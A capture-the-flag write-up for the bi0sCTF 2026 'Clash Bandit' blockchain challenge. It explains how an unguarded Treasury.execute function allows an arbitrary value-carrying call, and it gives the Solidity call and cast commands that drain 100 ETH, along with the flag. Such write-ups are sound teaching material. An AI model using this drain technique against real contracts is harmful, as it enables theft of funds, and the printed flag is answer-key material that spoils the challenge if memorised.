# Clash Bandit

**Event:** bi0sCTF 2026
**Category:** Blockchain
**Flag:** `bi0sctf{3z_us3r_3sc4L473_3x3cu70r_c0ll1510nr33n7rY}`

---

contract that funds a `Treasury` with 100 ETH through an `ExecutionModule`.
**Objective (from `isSolved`):** make `player.balance > 100 ether`.
**Stack:** Foundry / Solidity `0.8.16`, three contracts modelling an ERC-7579
account (`Treasury`), an installed executor module (`ExecutionModule`), and the
`Setup` harness. 61 teams solved it; first blood at ~2 minutes.

## Summary

The challenge dresses up a trivial bug in a lot of ERC-7579 machinery: an
executor-only withdrawal path, a whitelist of `(executor, user)` pairs, a
commit/apply permission-config scheme keyed by a `keccak256` hash, request
nonces, an ERC-1271 `isValidSignature` with an EIP-2 malleability guard, and a
`_locked` reentrancy flag. The flag text
(`user escalate executor collision reentry`) hints at an intended chain through
all of that.

None of it matters. `Treasury.execute` is a sibling of `Treasury.executeFromExecutor`,
but where `executeFromExecutor` gates the caller with
`installedModules[MODULE_TYPE_EXECUTOR][msg.sender]`, **`execute` has no access
control at all.** It decodes an attacker-supplied `(target, value, data)` and
performs `target.call{value: value}(data)` for anyone who calls it. Since the
`Treasury` holds the 100 ETH, one call forwards the whole balance to the player.

## The bug

From `src/Treasury.sol`, the two execution entry points side by side:

```solidity
// guarded: only an installed executor module may call this
function executeFromExecutor(bytes32, bytes calldata executionCalldata) external payable {
    if (_locked) revert Reentrancy();
    if (!installedModules[MODULE_TYPE_EXECUTOR][msg.sender]) revert NotExecutor(); // <- gate
    (address target, uint256 value, bytes memory data) =
        abi.decode(executionCalldata, (address, uint256, bytes));
    ...
}

// UNGUARDED: callable by anyone
function execute(bytes32, bytes calldata executionCalldata) external payable {
    if (_locked) revert Reentrancy();
    (address target, uint256 value, bytes memory data) =
        abi.decode(executionCalldata, (address, uint256, bytes));
    if (target == address(0)) revert ZeroAddress();
    _locked = true;
    (bool ok, ) = target.call{value: value}(data);   // arbitrary call, attacker-chosen
    _locked = false;
    require(ok, "exec failed");
}
```

`execute` is a raw "call anything with any value" primitive exposed to the world.
The only checks are the reentrancy flag and `target != 0` — neither constrains
*who* calls it or *where* the ETH goes.

Everything else in the handout is a decoy funnelling you toward a harder path:

- `withdraw` in `ExecutionModule` requires `msg.sender == tx.origin`, a
  `treasury.whitelisted(address(this), msg.sender)` entry, and routes through
  `executeFromExecutor` with a mandated `onFundsReceived` selector return — a
  whole dance that implies you must become whitelisted.
- `applyPermissionConfig` lets anyone *apply* the owner's committed config (the
  hash is already set in `Setup`), which would install `ExecutionModule` as an
  executor and whitelist the player — the "legit" route to `withdraw`.
- `withdrawFromRequest` temporarily flips `executeWhitelist` and leaves a
  reentrancy window (`req.to.call` before the flag is cleared) — the intended
  "collision/reentry" in the flag name.

You can ignore all of it.

## Setup state

`Setup` (`src/Setup.sol`) funds the treasury and leaves the player with the chain's
default gas balance:

```solidity
uint256 constant INITIAL_FUNDING = 100 ether;
...
(bool success,) = address(treasury).call{value: INITIAL_FUNDING}("");  // treasury = 100 ETH
...
function isSolved() public view returns (bool) {
    return player.balance > 100 ether;
}
```

Player starts with 1 ETH (anvil default). Draining the treasury's 100 ETH to the
player gives ~101 ETH (gas is paid from the player's own ETH), clearing the
`> 100 ether` bar.

## Exploit

A single transaction, sent by the player, with `target = player`, `value = 100 ether`,
`data = ""`:

```solidity
treasury.execute(
    bytes32(0),
    abi.encode(player, uint256(100 ether), bytes(""))
);
```

Driven with `cast` against the instance (connection details come from the
`nc <host> <port>` launcher — option 1 for `setup` / `player` / `player_pk` /
RPC, option 2 for the flag; the RPC is the same `host:port` over HTTP):

```bash
export PATH="$HOME/.foundry/bin:$PATH"
RPC=http://<host>:<port>
PK=<player_pk>
PLAYER=<player>
T=$(cast call <setup> "treasury()(address)" --rpc-url $RPC)

# executionCalldata = abi.encode(target, value, data)
EC=$(cast abi-encode "f(address,uint256,bytes)" $PLAYER 100000000000000000000 0x)

cast send $T "execute(bytes32,bytes)" \
  0x0000000000000000000000000000000000000000000000000000000000000000 \
  $EC --private-key $PK --rpc-url $RPC
```

Result:

```
player bal: 100999969894897269682   # ~101 ETH
isSolved():  true
```

Then option 2 on the launcher returns the flag.

## Flag

```
bi0sctf{3z_us3r_3sc4L473_3x3cu70r_c0ll1510nr33n7rY}
```

## Takeaways

- When two near-identical functions differ, diff them line by line. The guard on
  `executeFromExecutor` is exactly the thing missing from `execute`; the entire
  "install an executor → get whitelisted → reenter" storyline exists to keep your
  eyes off the unguarded twin.
- A 2-minute first blood is itself a signal that the intended-looking path is a
  red herring — the fast solve was the unauthenticated `execute`, not the
  collision/reentrancy the flag text describes.
- Any externally callable function that performs `target.call{value}(data)` with
  caller-controlled arguments and no authorization is a full treasury drain.
